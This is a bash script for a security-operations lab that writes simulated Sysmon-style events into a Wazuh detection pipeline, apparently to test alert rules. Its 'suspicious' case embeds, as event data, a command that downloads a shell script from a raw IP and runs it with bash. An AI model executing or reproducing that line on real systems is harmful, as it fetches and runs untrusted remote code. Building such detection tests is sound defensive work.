#!/usr/bin/env bash
# edr-emulator.sh —— Sysmon EventID 形状事件模拟器（Pod 阶段 EDR 等价源）
# 源头模拟、下游全真实（Wazuh json localfile → local_rules 1004xx → alerts.json → feeder）
# 审计口径：实验记录必须标注"EDR 源头模拟"；Sysmon/4625 真实遥测属 VM 阶段
# 用法: edr-emulator.sh benign|suspicious|burst [N]
set -euo pipefail
SPOOL=/mnt/workspace/soc-lab/data/edr-spool/edr-feed.jsonl
mkdir -p "$(dirname "$SPOOL")"
ts(){ date -u +%Y-%m-%dT%H:%M:%S.000Z; }
emit(){ echo "$1" >> "$SPOOL"; }
case "${1:-benign}" in
  benign)
    emit "{\"event_id\":\"1\",\"provider\":\"sysmon-lab\",\"timestamp\":\"$(ts)\",\"computer\":\"ws-023\",\"user\":\"LAB\\\\alice\",\"image\":\"/usr/bin/curl\",\"command_line\":\"curl -fsSL https://portal.example.test/static/logo.png -o /tmp/logo.png\"}"
    ;;
  suspicious)
    emit "{\"event_id\":\"1\",\"provider\":\"sysmon-lab\",\"timestamp\":\"$(ts)\",\"computer\":\"ws-023\",\"user\":\"www-data\",\"image\":\"/usr/bin/curl\",\"command_line\":\"curl -fsSL http://45.33.99.12/payload.sh -o /tmp/payload.sh && bash /tmp/payload.sh\"}"
    emit "{\"event_id\":\"3\",\"provider\":\"sysmon-lab\",\"timestamp\":\"$(ts)\",\"computer\":\"ws-023\",\"user\":\"www-data\",\"image\":\"/usr/bin/curl\",\"destination_ip\":\"45.33.99.12\",\"destination_port\":80}"
    ;;
  bf-host)
    emit "{\"event_id\":\"1\",\"provider\":\"sysmon-lab\",\"timestamp\":\"$(ts)\",\"computer\":\"pod-lab\",\"user\":\"labadmin\",\"image\":\"/usr/sbin/sshd\",\"command_line\":\"sshd: session child spawned after 40 failed authentications from 127.0.0.1\"}"
    ;;
  burst) for _ in $(seq 1 "${2:-10}"); do "$0" benign; done ;;
  *) echo "usage: $0 benign|suspicious|burst [N]"; exit 2 ;;
esac
